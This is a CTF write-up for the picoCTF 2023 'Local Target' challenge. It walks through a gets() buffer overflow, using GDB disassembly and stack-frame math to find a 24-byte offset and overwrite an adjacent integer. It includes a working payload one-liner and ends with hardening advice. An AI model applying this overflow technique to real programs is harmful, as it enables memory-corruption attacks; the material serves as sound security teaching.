---
title: "picoCTF 2023 — Local Target"
description: "Stack layout walkthrough for picoCTF 2023 Local Target: calculating exact byte distance between a local char buffer and an adjacent int variable in GDB."
pubDate: "2026-10-03"
slug: "picoctf-2023-local-target"
category: "Pwn"
series: "picoctf"
seriesOrder: 26
difficulty: "Beginner"
tags: ["picoctf", "pwn", "buffer-overflow", "gdb", "x86-64"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 5
---

# picoCTF 2023 — Local Target

Staring at two back-to-back variable declarations in C—a 16-byte `char` array followed by an `int`—it is tempting to send 17 bytes and expect byte 17 to land in the integer. On x86-64, that guess misses completely: the integer stays untouched until byte 25. **picoCTF 2023 — Local Target** is built around that exact gap between C source syntax and the stack frame GCC actually emits.

![Suisei](/assets/images/maze/suipad.gif)

---

## Why C Declaration Order Lies About the Stack

The challenge provides both `local-target.c` and the compiled ELF binary. Inside `main()`, two local variables sit near the entry point:

```c
char input[16];
int num = 64;

printf("Enter a string: ");
fflush(stdout);
gets(input);

printf("\nnum is %d\n", num);
if (num == 65) {
    printf("You win!\n");
    fflush(stdout);
    // Open and print flag.txt
}
```

The bug is an unbounded write through `gets(input)`. Because `gets()` reads bytes from `stdin` until a newline (`0x0a`) or `EOF` without knowing the destination buffer's 16-byte limit, anything past byte 16 spills upward toward higher stack addresses—toward `rbp` and the saved return address.

Unlike a classic `RIP`-hijack challenge, we do not need shellcode or a `ret2win` gadget here. We only need to flip `num` from `64` (`0x40`) to `65` (`0x41`). Why doesn't the C standard guarantee `num` sits at `input + 16`? Because the compiler is free to reorder locals, insert alignment padding, and round the entire frame size up to a 16-byte boundary as required by the System V AMD64 ABI before `main` issues any `call` instructions. Guessing offsets from source code fails as soon as alignment, optimization flags (`-O2`), or stack-protector reordering change the layout.

---

## Disassembling main and Mapping the Frame

Before opening a debugger, a quick triage with `file` and `checksec` (or `readelf -l` / `readelf -s`) tells us whether stack canaries or PIE are active. Then disassembling `main` in GDB shows the true byte offsets relative to `rbp`:

```text
$ file local-target
local-target: ELF 64-bit LSB executable, x86-64, dynamically linked, not stripped
$ gdb -q ./local-target
(gdb) disas main
Dump of assembler code for function main:
   0x0000000000401236 <+0>:     endbr64
   0x000000000040123a <+4>:     push   rbp
   0x000000000040123b <+5>:     mov    rbp,rsp
   0x000000000040123e <+8>:     sub    rsp,0x30
   0x0000000000401242 <+12>:    mov    DWORD PTR [rbp-0x8],0x40
   ...
   0x0000000000401271 <+59>:    lea    rax,[rbp-0x20]
   0x0000000000401275 <+63>:    mov    rdi,rax
   0x0000000000401278 <+66>:    call   0x4010c0 <gets@plt>
   0x000000000040127d <+71>:    mov    eax,DWORD PTR [rbp-0x8]
   ...
   0x0000000000401297 <+97>:    cmp    DWORD PTR [rbp-0x8],0x41
```

Reading those two stack-relative operands gives us the entire map:
- `input` starts at `[rbp - 0x20]` (`32` bytes below `rbp`).
- `num` lives at `[rbp - 0x8]` (`8` bytes below `rbp`).

Subtracting the two addresses gives the exact distance from `input[0]` to `num`:

`0x20 - 0x08 = 0x18` = **24 bytes**.

Visualizing the stack from low addresses (top of stack, `rsp`) up toward high addresses (`rbp`) makes the 8-byte compiler gap obvious:

```text
Low addresses
  [rbp - 0x30] .. [rbp - 0x21]  (16 bytes reserved / scratch space)
  [rbp - 0x20] .. [rbp - 0x11]  input[0..15]       (16 bytes)
  [rbp - 0x10] .. [rbp - 0x09]  compiler padding   ( 8 bytes)
  [rbp - 0x08] .. [rbp - 0x05]  num = 0x00000040   ( 4 bytes)  <-- target!
  [rbp - 0x04] .. [rbp - 0x01]  alignment padding  ( 4 bytes)
  [rbp + 0x00] .. [rbp + 0x07]  saved RBP          ( 8 bytes)
  [rbp + 0x08] .. [rbp + 0x0f]  saved RIP          ( 8 bytes)
High addresses
```

Even though `input` is declared as 16 bytes, GCC placed it 32 bytes below `rbp` and parked `num` 8 bytes below `rbp`, leaving an 8-byte gap between them.

---

## Little-Endian Byte Math & gets() Edge Cases

On little-endian x86-64, the 32-bit integer `65` (`0x00000041`) sits in memory least-significant byte first: `\x41\x00\x00\x00`. Notice how `gets()` interacts with that layout:

1. Writing `24` filler bytes fills `input[0..15]` plus the 8-byte alignment gap right up to `[rbp - 0x09]`.
2. Appending a single `'A'` (`0x41`) writes `0x41` into `[rbp - 0x08]`.
3. Because `gets()` appends a terminating `\x00` byte after the input stream ends, `[rbp - 0x07]` becomes `0x00`.
4. The upper two bytes (`[rbp - 0x06]` and `[rbp - 0x05]`) still hold `0x00` from the prologue's `mov DWORD PTR [rbp-0x8], 0x40`. Together, the 4 bytes at `[rbp - 0x08]` read `0x00000041` (`65`).

Watch out for two subtle failure modes when adapting this technique to other binaries:
- **Newline truncation:** `gets()` stops reading on `0x0a` (`\n`). If a target integer value contains `0x0a` in any byte (for example, `10`), `gets()` cuts the payload short right before writing that byte.
- **NUL bytes are fine in `gets()`, not in `strcpy()`:** Unlike string copy routines that halt at `\x00`, `gets()` happily copies NUL bytes into the buffer—though for `"A"` we do not even need an explicit `\x00`.

---

## Verifying the Overwrite in GDB

Before pointing an exploit at a remote socket, confirm the byte alignment locally by breaking right after `gets@plt` at `main+71` and dumping memory from `$rbp-0x20`:

```text
(gdb) b *main+71
(gdb) run <<< $(python3 -c 'print("B" * 24 + "A")')
(gdb) x/8wx $rbp-0x20
0x7fffffffe110: 0x42424242      0x42424242      0x42424242      0x42424242
0x7fffffffe120: 0x42424242      0x42424242      0x00000041      0x00000000
```

Six words of `0x42424242` (`24` bytes) sit right ahead of `0x00000041` (`65`). Running the binary outside GDB confirms the branch:

```bash
$ python3 -c 'print("B" * 24 + "A")' | ./local-target
Enter a string: 
num is 65
You win!
```

Sending 25 `'B'` bytes shifts `'B'` (`0x42`) into `[rbp-0x8]`, printing `num is 66` and failing the equality check—proving the 24-byte boundary down to the exact byte.

---

## Production Hardening & Detection

Even though `gets()` looks ancient, intra-frame stack corruption still appears in embedded C, legacy parsers, and JNI wrappers whenever unbounded writes (`scanf("%s")`, `strcpy`, unchecked `memcpy`) share a frame with state variables:

- **Eliminate `gets()` and unbounded `%s` reads:** Replace `gets(input)` with `fgets(input, sizeof(input), stdin)` and strip any trailing newline with `input[strcspn(input, "\n")] = '\0';`.
- **Don't treat stack canaries as complete protection:** Enabling `-fstack-protector-strong` places a random canary right below saved `RBP` and pushes `char` arrays closer to the canary (above scalar variables) so overflowing an array cannot touch scalars before hitting the canary. However, two adjacent arrays or structs can still corrupt each other before function return.
- **Turn on compile-time and CI safeguards:** Compile with `-Wall -Werror=implicit-function-declaration -Werror=deprecated-declarations -D_FORTIFY_SOURCE=3`, run AddressSanitizer (`-fsanitize=address,undefined`) during fuzzing, and flag dangerous C sinks (`gets`, `strcpy`, `sprintf`) in CI with `semgrep` rules before binaries ship.

Until next time — **Otsumachi!!** 💙☄️✨

![Cinema](/assets/images/protections/sui.gif)
